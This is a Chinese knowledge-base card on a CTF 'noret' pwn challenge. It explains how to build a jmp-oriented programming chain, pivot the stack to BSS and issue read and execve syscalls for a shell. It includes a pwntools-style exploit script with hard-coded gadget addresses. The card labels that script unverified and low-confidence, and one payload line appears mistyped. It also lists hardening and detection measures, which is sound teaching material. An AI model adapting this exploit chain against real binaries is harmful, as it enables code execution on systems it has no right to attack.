---
id: binary-pwn-rop-noret-jop-chain-bss-pivot-read-execve
title: noret 题：用 jmp 结尾的 gadget 组 JOP 链，栈迁移到 BSS 后布置 read + execve 系统调用
type: scenario
domain: binary
path: binary/pwn/rop
technique: noret-jop-chain-bss-pivot-read-execve
tags:
- pwn
- rop
- jop
- gadget
- stack-pivot
- syscall
- execve
- ctf
cve: []
severity: high
confidence: low
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1024
  verified_at: '2026-12-10T04:10:30+08:00'
  notes: 已对照原文 noret 节核对：原文仅一句「看汇编得到，和rop类似的jop打法（jmp oriented programming），只需要布置栈空间即可」，exp 给出三段 feedback 与 0x4010e0 等地址；卡内按 exp 还原迁移 pop rsp→BSS、BSS 写 JOP 程序、magic 0x401010 触发与 execve 收尾的骨架，并明确标注 gadget 语义需按二进制复核、confidence low，处理诚实。原文反汇编图未随抓取提供，属原文信息不足而非编造。dedup 无 likely_duplicate（均为 ret2syscall/栈迁移等不同链）；未本机复跑。
url: /docs/binary/pwn/rop/binary-pwn-rop-noret-jop-chain-bss-pivot-read-execve/
draft: false
kb_aliases:
- JOP
- jmp oriented programming
- 无 ret 的 ROP
- BSS JOP 链
---

## 一句话结论

当程序的代码结构让常规 ret-ROP 不可用（noret），但存在以 jmp/call 间接跳转结尾的 gadget 时，可以构造 JOP（jmp-oriented programming）链：先用 pop rsp 类 gadget 把栈迁移到 BSS，再在 BSS 上按各 gadget 的约定摆放寄存器值与下一跳地址，逐个执行完成 read(0, bss, n) 写入 "/bin/sh" 与 execve(59, binsh, 0, 0) 系统调用拿到 shell。

## 原理

- **JOP 与 ROP 的本质区别**：ROP 用 ret 从栈弹出下一跳；JOP 用 `jmp reg` / `jmp [mem]` / `call reg` 等间接转移，控制流目标来自寄存器或内存槽。CPU 指令集同时提供这些间接跳转，因此没有可用的 ret 链并不妨碍复用代码片段。
- **JOP 需要调度器**：gadget 末尾的 jmp 指向下一 gadget，下一跳地址由前一个 gadget 从可控内存取出（或由前置 gadget 装入寄存器），形成链式推进；每条 gadget 顺带完成寄存器装载、xor、syscall 等语义。
- **原文环境**：题目代码结构天然提供了以 jmp 结尾的片段。exp 中固定地址 0x401000/0x40101B/0x401021/0x401024/0x40100A/0x40115D/0x4010E0 分别承担 rdi/rsi/rdx/rax 装载、xor rax、read、syscall 等角色（按 exp 中重复出现的地址与参数顺序归纳）。
- **原文链形态**：第一次 feedback 溢出把返回地址换成 pop rsp 类 gadget 并给出 BSS 目标，完成栈迁移；第二次 feedback 把 JOP 程序写入 BSS（链中安排 read 与参数槽）；第三次 feedback 用 magic 值（0x401010）触发进入链，最终执行 execve syscall。
- **为什么成立**：JOP 只要求「可控内存 + 间接跳转指令」，不要求栈可执行；所有片段都在原有代码段，NX 无关。
- **不确定点**：原文对该题只有一句「和 rop 类似的 jop 打法，只需要布置栈空间即可」的描述，随文反汇编图未提供；上面对 gadget 角色的划分来自 exp 结构，具体每个 gadget 的真实语义（消耗哪些槽、如何取下一跳）必须在目标二进制上重新确认。本卡 confidence 标 low。

## 触发条件

- 程序可用 gadget 以 jmp/call 间接跳转结尾，或 ret 链不可用、被刻意限制。
- 存在栈溢出可控制返回地址与栈上槽位；存在可写且地址已知的 BSS 区域用于存放 JOP 程序。
- 能找到完成所需语义的 gadget 组合（寄存器装载、read/write、syscall）或可调用的函数。
- 无 PIE 或已泄露代码/BSS 基址。

## 利用步骤

1. 反汇编/ROPgadget 搜索以 `jmp reg`、`jmp [mem]`、`call reg` 结尾的片段，标注每个片段消耗哪些内存槽、装载哪个寄存器、下一跳从哪里取。
2. 确定栈迁移 gadget（pop rsp 类）与 BSS 上的固定落点。
3. 第一次 feedback 溢出：填充 + 迁移 gadget + BSS 目标。
4. 第二次 feedback 把 JOP 程序写入 BSS：按 gadget 约定摆放 read(0, bss, n)、"/bin/sh" 与 execve 参数（rax=59、rdi=binsh、rsi=0、rdx=0 由装载/xor gadget 完成）。
5. 第三次 feedback 写入 magic 值触发进入链；syscall 执行 execve 拿 shell。

## PoC

```python
# amd64；地址与槽位来自原文 exp，未复跑，仅示意 JOP 链形态
syscall = 0x4010e0
bss = elf.bss() + 0x800
rsi = 0x40101B; rdi = 0x401000; rdx = 0x401021; rax = 0x401024
xor_rax = 0x40100A; read = 0x40115D; rsp = 0x40108F; ret = 0x401165

sd(b'a'*0x100 + flat(rsp, bss-8)).ljust(0x168, b'\0')   # feedback 1：迁移栈

chain  = p64(bss-0x81) + p64(bss-0x80) + p64(bss-0x78) + p64(rsi)
chain += p64(rsi) + p64(binsh) + p64(rax) + p64(rdi) + p64(rdx)
chain += p64(bss-0x78) + p64(xor_rax) + p64(59)
chain += p64(rax) + p64(rdx) + p64(0) + p64(syscall) + p64(rsi) + p64(rdi)
chain += p64(binsh) + p64(ret) + p64(rdx) + b'/bin/sh\x00'
pl = chain.ljust(0x100, b'\x00') + p64(rsp) + p64(bss-0x110)
sd(pl.ljust(0x168, b'\x00'))                            # feedback 2：写 JOP 程序

sd(b'a'*0x100 + p64(0x401010))                          # feedback 3：触发
```

说明：binsh 由原文 exp 按 bss 偏移计算；该骨架保留原文地址以示意链形态，gadget 语义需按目标二进制确认，未在本机执行。

## 变体与关联

- 常规 ROP 链见 [[binary-pwn-stack-ret2syscall-64bit-bss-binsh-execve]] 与 ret2csu 系列；本卡适用于 ret 不可用而间接跳转可用的场景。
- 寄存器间接跳转执行 shellcode（ret2reg）见 [[binary-pwn-stack-ret2reg-call-eax-stack-shellcode]]；JOP 与 COP（call-oriented programming）的区别在于链尾转移用 jmp 还是 call。
- 栈迁移类见 [[binary-pwn-stack-pivot-leave-ret-bss]]、[[binary-pwn-rop-mov-rsp-rdi-jmp-r13-system]]。
- 边界：找不到语义合适的 jmp 型 gadget、BSS 地址不可知，或程序本身仍可用 ret 链（此时普通 ROP 更简单）时不采用本手法。

## 检测与防御

- **加固**：PIE/ASLR 使 gadget/BSS 地址不可预测；CET/IBT 限制间接跳转目标；控制流完整性（CFI）校验 jmp/call 目标。
- **检测**：执行流在非调用点之间反复间接跳转、栈指针被 pop rsp 类 gadget 改写、BSS 中出现密集的函数地址序列、随后出现 execve syscall。
- **防御**：编译器 CFI、硬件 CET、seccomp 限制 execve；避免导出固定地址的间接跳转 gadget。
